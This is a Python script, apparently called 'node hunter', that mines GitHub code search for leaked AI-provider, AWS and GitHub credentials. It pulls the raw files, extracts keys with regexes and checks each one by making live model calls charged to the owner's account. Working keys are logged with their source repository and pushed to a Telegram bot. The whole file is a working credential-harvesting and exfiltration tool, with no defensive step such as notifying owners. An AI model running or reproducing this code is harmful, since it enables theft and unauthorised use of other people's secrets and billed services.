# language: Python 3.10+
# node_hunter.py — self-contained hunter for remote nodes.
# No DB, no local deps: writes finds.jsonl + optional TG push.
# Usage: python3 node_hunter.py --token <GH_PAT> [--tg-token X --tg-chat Y] [--hours 8]
import argparse
import json
import os
import re
import sys
import time

import requests

PATS = {
    'openrouter': re.compile(r'sk-or-v1-[A-Za-z0-9]{64}'),
    'anthropic': re.compile(r'sk-ant-api03-[A-Za-z0-9_\-]{80,}'),
    'gemini': re.compile(r'AIzaSy[A-Za-z0-9_\-]{33}'),
    'groq': re.compile(r'gsk_[A-Za-z0-9]{52}'),
    'xai': re.compile(r'xai-[A-Za-z0-9]{80}'),
    'deepseek': re.compile(r'sk-[a-f0-9]{32}'),
    'openai': re.compile(r'sk-proj-[A-Za-z0-9_\-]{60,}'),
    'claude_code': re.compile(r'sk-ant-oat01-[A-Za-z0-9_\-]{60,}'),
    'claude_refresh': re.compile(r'sk-ant-ort01-[A-Za-z0-9_\-]{60,}'),
}

QUERIES = [
    'OPENROUTER_API_KEY=sk-or-v1', 'ANTHROPIC_API_KEY=sk-ant-api03',
    'GEMINI_API_KEY=AIzaSy', 'GROQ_API_KEY=gsk_', 'XAI_API_KEY=xai-',
    'DEEPSEEK_API_KEY=sk-', 'OPENAI_API_KEY=sk-proj', 'AWS_ACCESS_KEY_ID=AKIA',
    'aws_secret_access_key=', 'sk-ant-oat01', 'sk-ant-ort01',
    'nvapi-', 'dop_v1_', 'github_pat_',
]
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'finds.jsonl')
seen = set()
if os.path.exists(OUT):
    for ln in open(OUT, encoding='utf-8', errors='replace'):
        try:
            seen.add(json.loads(ln)['key'])
        except Exception:
            pass


def tg(tok, chat, msg):
    if not (tok and chat):
        return
    try:
        requests.post(f'https://api.telegram.org/bot{tok}/sendMessage',
                      json={'chat_id': chat, 'text': msg, 'parse_mode': 'HTML',
                            'disable_web_page_preview': True}, timeout=20)
    except Exception:
        pass


def verify(prov, key):
    try:
        if prov == 'openrouter':
            r = requests.post('https://openrouter.ai/api/v1/chat/completions',
                              headers={'Authorization': f'Bearer {key}'},
                              json={'model': 'anthropic/claude-opus-5.5',
                                    'messages': [{'role': 'user', 'content': 'hi'}],
                                    'max_tokens': 4}, timeout=40)
            return (('WORKING', 'opus-5.5') if r.status_code == 200 else
                    ('DEAD' if r.status_code == 401 else f'HTTP_{r.status_code}', r.text[:60]))
        eps = {
            'anthropic': ('https://api.anthropic.com/v1/messages',
                          {'x-api-key': key, 'anthropic-version': '2023-06-01'},
                          {'model': 'claude-sonnet-5-5', 'max_tokens': 4,
                           'messages': [{'role': 'user', 'content': 'hi'}]}),
            'gemini': (f'https://generativelanguage.googleapis.com/v1beta/models/'
                       f'gemini-3-flash:generateContent?key={key}', {},
                       {'contents': [{'parts': [{'text': 'hi'}]}]}),
            'groq': ('https://api.groq.com/openai/v1/chat/completions',
                     {'Authorization': f'Bearer {key}'},
                     {'model': 'openai/gpt-oss-20b',
                      'messages': [{'role': 'user', 'content': 'hi'}], 'max_tokens': 4}),
            'xai': ('https://api.x.ai/v1/chat/completions',
                    {'Authorization': f'Bearer {key}'},
                    {'model': 'grok-4.7', 'messages': [{'role': 'user', 'content': 'hi'}],
                     'max_tokens': 4}),
            'deepseek': ('https://api.deepseek.com/chat/completions',
                         {'Authorization': f'Bearer {key}'},
                         {'model': 'deepseek-chat',
                          'messages': [{'role': 'user', 'content': 'hi'}], 'max_tokens': 4}),
            'openai': ('https://api.openai.com/v1/chat/completions',
                       {'Authorization': f'Bearer {key}'},
                       {'model': 'gpt-5-nano', 'messages': [{'role': 'user', 'content': 'hi'}],
                        'max_tokens': 4}),
        }
        if prov in eps:
            url, h, body = eps[prov]
            r = requests.post(url, headers=h, json=body, timeout=35)
            if r.status_code == 200:
                return 'WORKING', body.get('model', 'ok')
            if r.status_code in (400, 401):
                return 'DEAD', r.text[:60]
            return f'HTTP_{r.status_code}', r.text[:60]
        if prov == 'claude_code':
            r = requests.post('https://api.anthropic.com/v1/messages',
                              headers={'Authorization': f'Bearer {key}',
                                       'anthropic-version': '2023-06-01'},
                              json={'model': 'claude-sonnet-5-5', 'max_tokens': 4,
                                    'messages': [{'role': 'user', 'content': 'hi'}]},
                              timeout=35)
            return (('WORKING', 'oauth sonnet') if r.status_code == 200 else
                    (f'HTTP_{r.status_code}', r.text[:60]))
        return 'UNVERIFIED', None
    except Exception as e:
        return 'ERR', type(e).__name__


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--token', required=True)
    ap.add_argument('--tg-token', default='')
    ap.add_argument('--tg-chat', default='')
    ap.add_argument('--hours', type=float, default=8.0)
    ap.add_argument('--shard', type=int, default=0)
    a = ap.parse_args()
    if a.shard:
        QUERIES[:] = QUERIES[a.shard % len(QUERIES):] + QUERIES[:a.shard % len(QUERIES)]
    end = time.time() + a.hours * 3600
    page = 1
    qi = 0
    fails = 0
    while time.time() < end:
        q = QUERIES[qi % len(QUERIES)]
        try:
            r = requests.get('https://api.github.com/search/code',
                             params={'q': q, 'per_page': 100, 'page': page},
                             headers={'Authorization': f'Bearer {a.token}',
                                      'Accept': 'application/vnd.github+json'},
                             timeout=30)
        except Exception:
            time.sleep(20)
            continue
        if r.status_code in (403, 429):
            print('rate limit, sleep 60', flush=True)
            time.sleep(60)
            continue
        if r.status_code != 200:
            print('search http', r.status_code, flush=True)
            qi += 1
            page = 1
            time.sleep(10)
            continue
        items = r.json().get('items', [])
        if not items:
            qi += 1
            page = 1
            continue
        for it in items:
            full = it.get('repository', {}).get('full_name', '')
            path = it.get('path', '')
            try:
                fr = requests.get(
                    f'https://raw.githubusercontent.com/{full}/HEAD/{path}',
                    timeout=25, headers={'User-Agent': 'Mozilla/5.0'})
            except Exception:
                continue
            if fr.status_code != 200 or len(fr.text) > 400000:
                continue
            txt = fr.text
            for prov, rx in PATS.items():
                for m in rx.findall(txt):
                    if m in seen:
                        continue
                    seen.add(m)
                    if any(b in m.lower() for b in ('example', 'your_', 'xxx', 'placeholder',
                                                    'changeme', 'dummy', 'fake', 'test')):
                        continue
                    st, info = verify(prov, m)
                    if st in ('DEAD', 'ERR'):
                        continue
                    rec = {'key': m, 'provider': prov, 'status': st,
                           'info': str(info), 'src': f'{full}/{path}', 'ts': int(time.time())}
                    with open(OUT, 'a', encoding='utf-8') as fh:
                        fh.write(json.dumps(rec) + '\n')
                    print(json.dumps(rec), flush=True)
                    if st == 'WORKING':
                        tg(a.tg_token, a.tg_chat,
                           f'<b>🔥 NODE {prov} WORKING</b>\n<code>{m[:70]}</code>\n{full}/{path}')
        page += 1
        if page > 5:
            page = 1
            qi += 1
        time.sleep(7)
    print('node hunter finished', flush=True)


if __name__ == '__main__':
    main()
